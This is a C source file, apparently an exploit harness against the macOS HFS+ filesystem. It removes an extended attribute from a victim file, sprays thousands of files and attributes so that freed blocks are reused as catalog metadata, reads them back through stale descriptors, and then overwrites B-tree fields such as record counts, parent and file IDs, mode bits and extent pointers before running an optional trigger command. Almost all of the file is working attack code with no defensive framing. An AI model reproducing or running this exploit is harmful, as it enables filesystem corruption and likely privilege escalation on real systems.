#include <errno.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <ctype.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/xattr.h>
#include <unistd.h>

static void usage(const char *argv0)
{
    fprintf(stderr,
            "usage: %s <victim-path> <xattr-name> <old-dir> <new-dir> [old-count] [create-count]\n",
            argv0);
}

static int env_enabled(const char *name)
{
    const char *value = getenv(name);

    return value && value[0] && strcmp(value, "0") != 0;
}

static int env_int(const char *name, int fallback)
{
    const char *value = getenv(name);
    char *end = NULL;
    long parsed;

    if (!value || !*value) {
        return fallback;
    }
    errno = 0;
    parsed = strtol(value, &end, 0);
    if (errno || !end || *end || parsed < 0 || parsed > 0x7fffffff) {
        fprintf(stderr, "bad %s=%s\n", name, value);
        exit(2);
    }
    return (int)parsed;
}

static uint32_t env_u32(const char *name, uint32_t fallback)
{
    const char *value = getenv(name);
    char *end = NULL;
    unsigned long parsed;

    if (!value || !*value) {
        return fallback;
    }
    errno = 0;
    parsed = strtoul(value, &end, 0);
    if (errno || !end || *end || parsed > 0xffffffffUL) {
        fprintf(stderr, "bad %s=%s\n", name, value);
        exit(2);
    }
    return (uint32_t)parsed;
}

static uint16_t be16(const uint8_t *p)
{
    return (uint16_t)(((uint16_t)p[0] << 8) | p[1]);
}

static uint32_t be32(const uint8_t *p)
{
    return ((uint32_t)p[0] << 24) |
           ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) |
           p[3];
}

static uint64_t be64(const uint8_t *p)
{
    return ((uint64_t)be32(p) << 32) | be32(p + 4);
}

static void put_be16(uint8_t *p, uint16_t value)
{
    p[0] = (uint8_t)(value >> 8);
    p[1] = (uint8_t)value;
}

static void put_be32(uint8_t *p, uint32_t value)
{
    p[0] = (uint8_t)(value >> 24);
    p[1] = (uint8_t)(value >> 16);
    p[2] = (uint8_t)(value >> 8);
    p[3] = (uint8_t)value;
}

static void put_be64(uint8_t *p, uint64_t value)
{
    put_be32(p, (uint32_t)(value >> 32));
    put_be32(p + 4, (uint32_t)value);
}

static int raise_nofile(size_t wanted)
{
    struct rlimit lim;
    rlim_t target;

    if (getrlimit(RLIMIT_NOFILE, &lim) != 0) {
        perror("getrlimit");
        return -1;
    }
    target = (rlim_t)(wanted + 128);
    if (lim.rlim_max != RLIM_INFINITY && target > lim.rlim_max) {
        target = lim.rlim_max;
    }
    if (lim.rlim_cur < target) {
        lim.rlim_cur = target;
        if (setrlimit(RLIMIT_NOFILE, &lim) != 0) {
            perror("setrlimit");
        }
    }
    return 0;
}

static void print_head(const char *label, const uint8_t *buf, size_t len)
{
    size_t n = len < 64 ? len : 64;

    printf("%s", label);
    for (size_t i = 0; i < n; i++) {
        printf("%02x", buf[i]);
    }
    printf(" ascii='");
    for (size_t i = 0; i < n; i++) {
        uint8_t c = buf[i];
        putchar(c >= 0x20 && c <= 0x7e ? c : '.');
    }
    printf("'\n");
}

static int looks_like_pair_file(const uint8_t *buf, ssize_t got)
{
    if (got < 8) {
        return 0;
    }
    return memcmp(buf, "HFSFILE", 7) == 0 ||
           memcmp(buf, "HFSPAIR", 7) == 0 ||
           memcmp(buf, "HFSSPELL", 8) == 0;
}

static int looks_like_btree_node(const uint8_t *buf, ssize_t got)
{
    uint8_t kind;
    uint16_t num_records;

    if (got < 14) {
        return 0;
    }
    kind = buf[8];
    num_records = ((uint16_t)buf[10] << 8) | buf[11];
    if (!(kind == 0x00 || kind == 0x01 || kind == 0xff)) {
        return 0;
    }
    return num_records > 0 && num_records < 512;
}

static int scan_thread_record(const uint8_t *buf,
                              size_t len,
                              size_t *data_off,
                              uint16_t *name_len,
                              uint16_t *record_type)
{
    uint16_t num_records;

    if (len < 4096 || !looks_like_btree_node(buf, (ssize_t)len)) {
        return 0;
    }
    num_records = be16(buf + 10);
    if (num_records > 256) {
        return 0;
    }
    for (uint16_t i = 0; i < num_records; i++) {
        size_t off = be16(buf + 4096 - 2 * (i + 1));
        size_t key_len;
        size_t data;
        uint16_t type;

        if (off < 14 || off + 10 >= 4096) {
            continue;
        }
        key_len = be16(buf + off);
        data = off + 2 + key_len;
        if (data + 10 > 4096) {
            continue;
        }
        type = be16(buf + data);
        if (type == 3 || type == 4) {
            *data_off = data;
            *name_len = be16(buf + data + 8);
            *record_type = type;
            return 1;
        }
    }
    return 0;
}

static int parse_indexed_field(const char *field, const char *prefix, int *index)
{
    const char *suffix;
    char *end = NULL;
    long parsed;
    size_t prefix_len = strlen(prefix);

    if (strncmp(field, prefix, prefix_len) != 0) {
        return 0;
    }
    suffix = field + prefix_len;
    if (!*suffix || !isdigit((unsigned char)*suffix)) {
        return 0;
    }
    errno = 0;
    parsed = strtol(suffix, &end, 10);
    if (errno || !end || *end || parsed < 0 || parsed > 255) {
        return 0;
    }
    *index = (int)parsed;
    return 1;
}

static int parse_df_extent_field(const char *field,
                                 const char *suffix,
                                 int *extent_index,
                                 int *record_index)
{
    int n = 0;
    int extent = -1;
    int record = -1;
    char parsed_suffix[16] = {0};

    if (sscanf(field, "dfext%d%15[a-z]%d%n", &extent, parsed_suffix, &record, &n) != 3) {
        return 0;
    }
    if (strcmp(parsed_suffix, suffix) != 0 || field[n] != '\0') {
        return 0;
    }
    if (extent < 0 || extent > 7 || record < 0 || record > 255) {
        return 0;
    }
    *extent_index = extent;
    *record_index = record;
    return 1;
}

static int catalog_record_offsets(const uint8_t *node,
                                  size_t node_len,
                                  int record_index,
                                  size_t *record_off,
                                  size_t *data_off)
{
    uint16_t num_records;
    uint16_t key_len;
    size_t off;
    size_t data;

    if (node_len < 4096 || record_index < 0 || !looks_like_btree_node(node, (ssize_t)node_len)) {
        return 0;
    }
    num_records = be16(node + 10);
    if ((uint16_t)record_index >= num_records || num_records > 256) {
        return 0;
    }
    off = be16(node + 4096 - 2 * ((size_t)record_index + 1));
    if (off < 14 || off + 8 >= node_len) {
        return 0;
    }
    key_len = be16(node + off);
    data = off + 2 + key_len;
    if (data & 1) {
        data++;
    }
    if (data + 10 > node_len) {
        return 0;
    }
    *record_off = off;
    *data_off = data;
    return 1;
}

static int sample_old_fds(int *fds, size_t count, size_t created, int *first_hit)
{
    uint8_t head[4096];
    int hits = 0;

    for (size_t i = 0; i < count; i++) {
        ssize_t got;

        if (fds[i] < 0) {
            continue;
        }
        if (env_enabled("HFSXATTR_METADATA_OLD_NOCACHE")) {
            (void)fcntl(fds[i], F_NOCACHE, 1);
        }
        memset(head, 0, sizeof(head));
        errno = 0;
        got = pread(fds[i], head, sizeof(head), 0);
        if (got <= 0) {
            printf("[*] sample created=%zu old_idx=%zu fd=%d read=%zd errno=%d (%s)\n",
                   created, i, fds[i], got, errno, errno ? strerror(errno) : "ok");
            continue;
        }
        if (!looks_like_pair_file(head, got)) {
            int btree = looks_like_btree_node(head, got);
            uint8_t kind = got > 8 ? head[8] : 0;
            uint16_t num_records = got > 11 ? (((uint16_t)head[10] << 8) | head[11]) : 0;
            size_t thread_data_off = 0;
            uint16_t thread_name_len = 0;
            uint16_t thread_type = 0;
            int has_thread = scan_thread_record(head,
                                                (size_t)got,
                                                &thread_data_off,
                                                &thread_name_len,
                                                &thread_type);
            printf("[*] metadata-candidate created=%zu old_idx=%zu fd=%d read=%zd kind=0x%02x records=%u btree=%d\n",
                   created, i, fds[i], got, kind, num_records, btree);
            if (has_thread) {
                printf("[*] metadata-thread old_idx=%zu data_off=%zu type=%u name_len=%u\n",
                       i, thread_data_off, thread_type, thread_name_len);
            }
            print_head("[*] metadata-head=", head, sizeof(head));
            if (*first_hit < 0 &&
                (!env_enabled("HFSXATTR_POISON_ONLY_BTREE") || btree) &&
                (!env_enabled("HFSXATTR_POISON_GETKEY_NAMELEN") || has_thread)) {
                *first_hit = (int)i;
                hits++;
            } else if (!env_enabled("HFSXATTR_POISON_ONLY_BTREE")) {
                hits++;
            }
        }
    }
    return hits;
}

static int poison_fd(int fd)
{
    uint8_t poison[4096];
    const char *catalog_field = getenv("HFSXATTR_POISON_CATALOG_FIELD");

    if (!env_enabled("HFSXATTR_POISON_METADATA_ON_HIT")) {
        return 0;
    }
    if (env_enabled("HFSXATTR_POISON_DISABLE_NOCACHE")) {
        errno = 0;
        if (fcntl(fd, F_NOCACHE, 0) != 0) {
            printf("[*] poison disable-nocache fd=%d rc=-1 errno=%d (%s)\n",
                   fd, errno, errno ? strerror(errno) : "ok");
        } else {
            printf("[*] poison disable-nocache fd=%d rc=0\n", fd);
        }
    }
    if (env_enabled("HFSXATTR_POISON_GETKEY_NAMELEN")) {
        uint16_t new_len = (uint16_t)env_int("HFSXATTR_GETKEY_NAMELEN", 0x0101);
        size_t data_off = 0;
        uint16_t old_len = 0;
        uint16_t record_type = 0;

        errno = 0;
        if (pread(fd, poison, sizeof(poison), 0) != (ssize_t)sizeof(poison)) {
            printf("[*] getkey-poison read fd=%d rc=-1 errno=%d (%s)\n",
                   fd, errno, errno ? strerror(errno) : "short");
            return -1;
        }
        if (!scan_thread_record(poison,
                                sizeof(poison),
                                &data_off,
                                &old_len,
                                &record_type)) {
            printf("[*] getkey-poison fd=%d no thread record\n", fd);
            return -1;
        }
        put_be16(poison + data_off + 8, new_len);
        printf("[*] getkey-poison fd=%d data_off=%zu type=%u name_len %u->%u\n",
               fd, data_off, record_type, old_len, new_len);
        errno = 0;
        if (pwrite(fd, poison, sizeof(poison), 0) != (ssize_t)sizeof(poison)) {
            printf("[*] getkey-poison write fd=%d rc=-1 errno=%d (%s)\n",
                   fd, errno, errno ? strerror(errno) : "short");
            return -1;
        }
        if (!env_enabled("HFSXATTR_POISON_SKIP_FSYNC")) {
            errno = 0;
            if (fsync(fd) != 0) {
                printf("[*] getkey-poison fsync fd=%d rc=-1 errno=%d (%s)\n",
                       fd, errno, errno ? strerror(errno) : "ok");
                return -1;
            }
        } else {
            printf("[*] getkey-poison fsync fd=%d skipped\n", fd);
        }
        return 0;
    }
    if (catalog_field && catalog_field[0]) {
        uint32_t value = env_u32("HFSXATTR_POISON_VALUE", 0);

        errno = 0;
        if (pread(fd, poison, sizeof(poison), 0) != (ssize_t)sizeof(poison)) {
            printf("[*] catalog-field-poison read fd=%d rc=-1 errno=%d (%s)\n",
                   fd, errno, errno ? strerror(errno) : "short");
            return -1;
        }
        if (strcmp(catalog_field, "kind") == 0) {
            uint8_t old = poison[8];
            poison[8] = (uint8_t)value;
            printf("[*] catalog-field-poison fd=%d field=kind 0x%02x->0x%02x\n",
                   fd, old, poison[8]);
        } else if (strcmp(catalog_field, "height") == 0) {
            uint8_t old = poison[9];
            poison[9] = (uint8_t)value;
            printf("[*] catalog-field-poison fd=%d field=height 0x%02x->0x%02x\n",
                   fd, old, poison[9]);
        } else if (strcmp(catalog_field, "records") == 0) {
            uint16_t old = be16(poison + 10);
            put_be16(poison + 10, (uint16_t)value);
            printf("[*] catalog-field-poison fd=%d field=records 0x%04x->0x%04x\n",
                   fd, old, (uint16_t)value);
        } else if (strcmp(catalog_field, "flink") == 0) {
            uint32_t old = be32(poison);
            put_be32(poison, value);
            printf("[*] catalog-field-poison fd=%d field=flink 0x%08x->0x%08x\n",
                   fd, old, value);
        } else if (strcmp(catalog_field, "blink") == 0) {
            uint32_t old = be32(poison + 4);
            put_be32(poison + 4, value);
            printf("[*] catalog-field-poison fd=%d field=blink 0x%08x->0x%08x\n",
                   fd, old, value);
        } else {
            int index = -1;
            int extent_index = -1;
            int rec_index = -1;
            size_t record_off = 0;
            size_t data_off = 0;

            if (parse_indexed_field(catalog_field, "offset", &index)) {
                size_t off = sizeof(poison) - 2 * ((size_t)index + 1);
                uint16_t old;

                if (off + 2 > sizeof(poison)) {
                    printf("[*] catalog-field-poison fd=%d bad offset index=%d\n",
                           fd, index);
                    return -1;
                }
                old = be16(poison + off);
                put_be16(poison + off, (uint16_t)value);
                printf("[*] catalog-field-poison fd=%d field=offset%d 0x%04x->0x%04x\n",
                       fd, index, old, (uint16_t)value);
            } else if (parse_indexed_field(catalog_field, "keylen", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                uint16_t old = be16(poison + record_off);
                (void)data_off;
                put_be16(poison + record_off, (uint16_t)value);
                printf("[*] catalog-field-poison fd=%d field=keylen%d off=0x%zx 0x%04x->0x%04x\n",
                       fd, index, record_off, old, (uint16_t)value);
            } else if (parse_indexed_field(catalog_field, "parent", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                uint32_t old = be32(poison + record_off + 2);
                (void)data_off;
                put_be32(poison + record_off + 2, value);
                printf("[*] catalog-field-poison fd=%d field=parent%d off=0x%zx 0x%08x->0x%08x\n",
                       fd, index, record_off + 2, old, value);
            } else if (parse_indexed_field(catalog_field, "namelen", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                uint16_t old = be16(poison + record_off + 6);
                (void)data_off;
                put_be16(poison + record_off + 6, (uint16_t)value);
                printf("[*] catalog-field-poison fd=%d field=namelen%d off=0x%zx 0x%04x->0x%04x\n",
                       fd, index, record_off + 6, old, (uint16_t)value);
            } else if (parse_indexed_field(catalog_field, "rectype", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                uint16_t old = be16(poison + data_off);
                put_be16(poison + data_off, (uint16_t)value);
                printf("[*] catalog-field-poison fd=%d field=rectype%d off=0x%zx 0x%04x->0x%04x\n",
                       fd, index, data_off, old, (uint16_t)value);
            } else if (parse_indexed_field(catalog_field, "mode", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                uint16_t old = be16(poison + data_off + 0x2a);
                (void)record_off;
                put_be16(poison + data_off + 0x2a, (uint16_t)value);
                printf("[*] catalog-field-poison fd=%d field=mode%d off=0x%zx 0x%04x->0x%04x\n",
                       fd, index, data_off + 0x2a, old, (uint16_t)value);
            } else if (parse_indexed_field(catalog_field, "dir", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                uint16_t old_type = be16(poison + data_off);
                uint16_t old_mode = be16(poison + data_off + 0x2a);
                (void)record_off;
                put_be16(poison + data_off, 1);
                put_be16(poison + data_off + 0x2a, (uint16_t)value);
                printf("[*] catalog-field-poison fd=%d field=dir%d type 0x%04x->0x0001 mode 0x%04x->0x%04x\n",
                       fd, index, old_type, old_mode, (uint16_t)value);
            } else if (parse_indexed_field(catalog_field, "dfblock", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                size_t fork_off = data_off + 0x58;
                size_t extent_off = data_off + 0x68;
                uint64_t old_size;
                uint32_t old_blocks;
                uint32_t old_start;
                uint32_t old_count;
                int extent;
                (void)record_off;
                if (extent_off + 8 * 8 > sizeof(poison)) {
                    printf("[*] catalog-field-poison fd=%d bad dfblock index=%d\n", fd, index);
                    return -1;
                }
                old_size = be64(poison + fork_off);
                old_blocks = be32(poison + fork_off + 12);
                old_start = be32(poison + extent_off);
                old_count = be32(poison + extent_off + 4);
                put_be64(poison + fork_off, 0x1000);
                put_be32(poison + fork_off + 12, 1);
                put_be32(poison + extent_off, value);
                put_be32(poison + extent_off + 4, 1);
                for (extent = 1; extent < 8; extent++) {
                    put_be32(poison + extent_off + (size_t)extent * 8, 0);
                    put_be32(poison + extent_off + (size_t)extent * 8 + 4, 0);
                }
                printf("[*] catalog-field-poison fd=%d field=dfblock%d data_off=0x%zx size 0x%016llx->0x0000000000001000 blocks 0x%08x->0x00000001 extent0 0x%08x/0x%08x->0x%08x/0x00000001\n",
                       fd, index, data_off, (unsigned long long)old_size,
                       old_blocks, old_start, old_count, value);
            } else if (parse_indexed_field(catalog_field, "dfsize", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                size_t off = data_off + 0x58;
                uint64_t old;
                (void)record_off;
                if (off + 8 > sizeof(poison)) {
                    printf("[*] catalog-field-poison fd=%d bad dfsize index=%d\n", fd, index);
                    return -1;
                }
                old = be64(poison + off);
                put_be64(poison + off, value);
                printf("[*] catalog-field-poison fd=%d field=dfsize%d off=0x%zx 0x%016llx->0x%016llx\n",
                       fd, index, off, (unsigned long long)old, (unsigned long long)value);
            } else if (parse_indexed_field(catalog_field, "dfblocks", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                size_t off = data_off + 0x64;
                uint32_t old;
                (void)record_off;
                if (off + 4 > sizeof(poison)) {
                    printf("[*] catalog-field-poison fd=%d bad dfblocks index=%d\n", fd, index);
                    return -1;
                }
                old = be32(poison + off);
                put_be32(poison + off, value);
                printf("[*] catalog-field-poison fd=%d field=dfblocks%d off=0x%zx 0x%08x->0x%08x\n",
                       fd, index, off, old, value);
            } else if (parse_df_extent_field(catalog_field, "start", &extent_index, &rec_index) &&
                       catalog_record_offsets(poison, sizeof(poison), rec_index, &record_off, &data_off)) {
                size_t off = data_off + 0x68 + (size_t)extent_index * 8;
                uint32_t old;
                if (off + 4 > sizeof(poison)) {
                    printf("[*] catalog-field-poison fd=%d bad dfext%dstart record=%d\n",
                           fd, extent_index, rec_index);
                    return -1;
                }
                old = be32(poison + off);
                put_be32(poison + off, value);
                printf("[*] catalog-field-poison fd=%d field=dfext%dstart%d record_off=0x%zx data_off=0x%zx off=0x%zx 0x%08x->0x%08x\n",
                       fd, extent_index, rec_index, record_off, data_off, off, old, value);
            } else if (parse_df_extent_field(catalog_field, "count", &extent_index, &rec_index) &&
                       catalog_record_offsets(poison, sizeof(poison), rec_index, &record_off, &data_off)) {
                size_t off = data_off + 0x68 + (size_t)extent_index * 8 + 4;
                uint32_t old;
                if (off + 4 > sizeof(poison)) {
                    printf("[*] catalog-field-poison fd=%d bad dfext%dcount record=%d\n",
                           fd, extent_index, rec_index);
                    return -1;
                }
                old = be32(poison + off);
                put_be32(poison + off, value);
                printf("[*] catalog-field-poison fd=%d field=dfext%dcount%d record_off=0x%zx data_off=0x%zx off=0x%zx 0x%08x->0x%08x\n",
                       fd, extent_index, rec_index, record_off, data_off, off, old, value);
            } else if (parse_indexed_field(catalog_field, "fileid", &index) &&
                       catalog_record_offsets(poison, sizeof(poison), index, &record_off, &data_off)) {
                uint32_t old = be32(poison + data_off + 8);
                put_be32(poison + data_off + 8, value);
                printf("[*] catalog-field-poison fd=%d field=fileid%d off=0x%zx 0x%08x->0x%08x\n",
                       fd, index, data_off + 8, old, value);
            } else {
                printf("[*] catalog-field-poison fd=%d unknown field=%s\n",
                       fd, catalog_field);
                return -1;
            }
        }
        errno = 0;
        if (pwrite(fd, poison, sizeof(poison), 0) != (ssize_t)sizeof(poison)) {
            printf("[*] catalog-field-poison write fd=%d rc=-1 errno=%d (%s)\n",
                   fd, errno, errno ? strerror(errno) : "short");
            return -1;
        }
        if (!env_enabled("HFSXATTR_POISON_SKIP_FSYNC")) {
            errno = 0;
            if (fsync(fd) != 0) {
                printf("[*] catalog-field-poison fsync fd=%d rc=-1 errno=%d (%s)\n",
                       fd, errno, errno ? strerror(errno) : "ok");
                return -1;
            }
        } else {
            printf("[*] catalog-field-poison fsync fd=%d skipped\n", fd);
        }
        return 0;
    }
    memset(poison, 'M', sizeof(poison));
    if (env_enabled("HFSXATTR_POISON_MMAP")) {
        void *map;

        memcpy(poison, "HFSMETAMMAP0000", 16);
        errno = 0;
        map = mmap(NULL, sizeof(poison), PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
        if (map == MAP_FAILED) {
            printf("[*] poison mmap fd=%d rc=-1 errno=%d (%s)\n",
                   fd, errno, errno ? strerror(errno) : "ok");
            return -1;
        }
        memcpy(map, poison, sizeof(poison));
        if (!env_enabled("HFSXATTR_POISON_SKIP_MSYNC")) {
            errno = 0;
            if (msync(map, sizeof(poison), MS_SYNC) != 0) {
                printf("[*] poison msync fd=%d rc=-1 errno=%d (%s)\n",
                       fd, errno, errno ? strerror(errno) : "ok");
                munmap(map, sizeof(poison));
                return -1;
            }
        } else {
            printf("[*] poison msync fd=%d skipped\n", fd);
        }
        munmap(map, sizeof(poison));
        printf("[*] poison mmap fd=%d wrote=%zu\n", fd, sizeof(poison));
        return 0;
    }
    memcpy(poison, "HFSMETAPOISON000", 16);
    errno = 0;
    if (pwrite(fd, poison, sizeof(poison), 0) != (ssize_t)sizeof(poison)) {
        printf("[*] poison fd=%d rc=-1 errno=%d (%s)\n",
               fd, errno, errno ? strerror(errno) : "short");
        return -1;
    }
    if (!env_enabled("HFSXATTR_POISON_SKIP_FSYNC")) {
        errno = 0;
        if (fsync(fd) != 0) {
            printf("[*] poison fsync fd=%d rc=-1 errno=%d (%s)\n",
                   fd, errno, errno ? strerror(errno) : "ok");
            return -1;
        }
    } else {
        printf("[*] poison fsync fd=%d skipped\n", fd);
    }
    printf("[*] poison fd=%d wrote=%zu\n", fd, sizeof(poison));
    return 0;
}

static int run_trigger_command(void)
{
    const char *cmd = getenv("HFSXATTR_TRIGGER_CMD");
    int rc;

    if (!cmd || !*cmd) {
        return 0;
    }
    printf("[*] trigger cmd=%s\n", cmd);
    fflush(stdout);
    errno = 0;
    rc = system(cmd);
    printf("[*] trigger rc=%d errno=%d (%s)\n",
           rc, errno, errno ? strerror(errno) : "ok");
    return rc;
}

static int set_metadata_xattr(const char *path, size_t idx)
{
    uint8_t value[256];
    size_t len = (size_t)env_int("HFSXATTR_METADATA_XATTR_LEN", 192);

    if (!env_enabled("HFSXATTR_METADATA_SETXATTR")) {
        return 0;
    }
    if (len > sizeof(value)) {
        len = sizeof(value);
    }
    memset(value, (int)('a' + (idx % 26)), len);
    if (len >= 32) {
        snprintf((char *)value, 32, "HFSMETAX%08zu", idx);
    }
    errno = 0;
    if (setxattr(path, "user.meta", value, len, 0, 0) != 0) {
        printf("[!] setxattr idx=%zu errno=%d (%s)\n", idx, errno, strerror(errno));
        return -1;
    }
    return 0;
}

static int unlink_old_paths(const char *old_dir, size_t old_count)
{
    int failures = 0;

    if (!env_enabled("HFSXATTR_METADATA_UNLINK_OLD_BEFORE_CLOSE")) {
        return 0;
    }
    for (size_t i = 0; i < old_count; i++) {
        char path[1024];

        snprintf(path, sizeof(path), "%s/blob_%08zu", old_dir, i);
        errno = 0;
        if (unlink(path) != 0) {
            failures++;
            printf("[!] unlink old idx=%zu errno=%d (%s)\n",
                   i, errno, strerror(errno));
        }
    }
    printf("[*] unlink-old-before-close count=%zu failures=%d\n",
           old_count, failures);
    return failures ? -1 : 0;
}

int main(int argc, char **argv)
{
    const char *victim;
    const char *attr;
    const char *old_dir;
    const char *new_dir;
    size_t old_count = 12;
    size_t create_count = 4000;
    int sample_every;
    int *old_fds = NULL;
    int *created_fds = NULL;
    size_t opened_old = 0;
    size_t created = 0;
    int first_hit = -1;
    int poisoned = 0;

    if (argc < 5 || argc > 7) {
        usage(argv[0]);
        return 2;
    }
    victim = argv[1];
    attr = argv[2];
    old_dir = argv[3];
    new_dir = argv[4];
    if (argc >= 6) {
        old_count = strtoull(argv[5], NULL, 0);
    }
    if (argc >= 7) {
        create_count = strtoull(argv[6], NULL, 0);
    }
    if (!old_count || !create_count) {
        usage(argv[0]);
        return 2;
    }

    sample_every = env_int("HFSXATTR_METADATA_SAMPLE_EVERY", 50);
    if (sample_every <= 0) {
        sample_every = 50;
    }
    (void)raise_nofile(old_count + create_count + 128);

    if (mkdir(new_dir, 0700) != 0 && errno != EEXIST) {
        perror("mkdir new_dir");
        return 1;
    }
    old_fds = calloc(old_count, sizeof(*old_fds));
    created_fds = calloc(create_count, sizeof(*created_fds));
    if (!old_fds || !created_fds) {
        perror("calloc");
        free(old_fds);
        free(created_fds);
        return 1;
    }
    for (size_t i = 0; i < old_count; i++) {
        char path[1024];

        old_fds[i] = -1;
        snprintf(path, sizeof(path), "%s/blob_%08zu", old_dir, i);
        old_fds[i] = open(path, O_RDWR);
        if (old_fds[i] < 0) {
            printf("[!] open old idx=%zu path=%s errno=%d (%s)\n",
                   i, path, errno, strerror(errno));
            break;
        }
        if (env_enabled("HFSXATTR_METADATA_OLD_NOCACHE")) {
            (void)fcntl(old_fds[i], F_NOCACHE, 1);
        }
        opened_old++;
    }
    printf("[*] old opened=%zu first_fd=%d\n", opened_old, opened_old ? old_fds[0] : -1);

    errno = 0;
    ssize_t xsize = getxattr(victim, attr, NULL, 0, 0, 0);
    printf("[*] before xattr_size=%zd errno=%d (%s)\n",
           xsize, errno, errno ? strerror(errno) : "ok");
    errno = 0;
    if (removexattr(victim, attr, 0) != 0) {
        printf("[!] removexattr rc=-1 errno=%d (%s)\n", errno, strerror(errno));
        free(old_fds);
        free(created_fds);
        return 1;
    }
    printf("[*] removexattr rc=0 errno=0 (ok)\n");

    (void)sample_old_fds(old_fds, opened_old, 0, &first_hit);
    if (env_enabled("HFSXATTR_STOP_AFTER_INITIAL_SAMPLE")) {
        printf("[*] stop-after-initial-sample first_hit=%d\n", first_hit);
        for (size_t i = 0; i < opened_old; i++) {
            if (old_fds[i] >= 0) {
                close(old_fds[i]);
            }
        }
        free(old_fds);
        free(created_fds);
        return first_hit >= 0 ? 0 : 3;
    }
    for (size_t i = 0; i < create_count; i++) {
        char path[1024];
        char name[256];
        int name_len = env_int("HFSXATTR_NEW_NAME_LEN", 240);
        size_t prefix_len;

        if (name_len < 16) {
            name_len = 16;
        }
        if (name_len > 255) {
            name_len = 255;
        }
        memset(name, 'n', sizeof(name));
        snprintf(name, sizeof(name), "meta_%08zu_", i);
        prefix_len = strlen(name);
        if ((size_t)name_len > prefix_len) {
            memset(name + prefix_len, 'x', (size_t)name_len - prefix_len);
        }
        name[name_len] = '\0';
        snprintf(path, sizeof(path), "%s/%s", new_dir, name);
        created_fds[i] = open(path, O_CREAT | O_RDWR | O_EXCL, 0600);
        if (created_fds[i] < 0) {
            printf("[!] create idx=%zu errno=%d (%s)\n", i, errno, strerror(errno));
            break;
        }
        if (set_metadata_xattr(path, i) != 0) {
            break;
        }
        if (env_enabled("HFSXATTR_METADATA_CLOSE_CREATED")) {
            close(created_fds[i]);
            created_fds[i] = -1;
        }
        created++;
        if ((created % (size_t)sample_every) == 0) {
            int hits = sample_old_fds(old_fds, opened_old, created, &first_hit);
            if (hits && first_hit >= 0) {
                if (!poisoned) {
                    (void)poison_fd(old_fds[first_hit]);
                    poisoned = 1;
                }
                if (!env_enabled("HFSXATTR_METADATA_CONTINUE_AFTER_HIT")) {
                    break;
                }
            }
        }
    }
    if ((created % (size_t)sample_every) != 0) {
        (void)sample_old_fds(old_fds, opened_old, created, &first_hit);
    }
    printf("[*] metadata-reclaim summary created=%zu first_hit=%d\n", created, first_hit);
    (void)run_trigger_command();
    (void)unlink_old_paths(old_dir, opened_old);

    for (size_t i = 0; i < create_count; i++) {
        if (created_fds[i] >= 0) {
            close(created_fds[i]);
        }
    }
    for (size_t i = 0; i < opened_old; i++) {
        if (old_fds[i] >= 0) {
            close(old_fds[i]);
        }
    }
    free(old_fds);
    free(created_fds);
    return first_hit >= 0 ? 0 : 3;
}
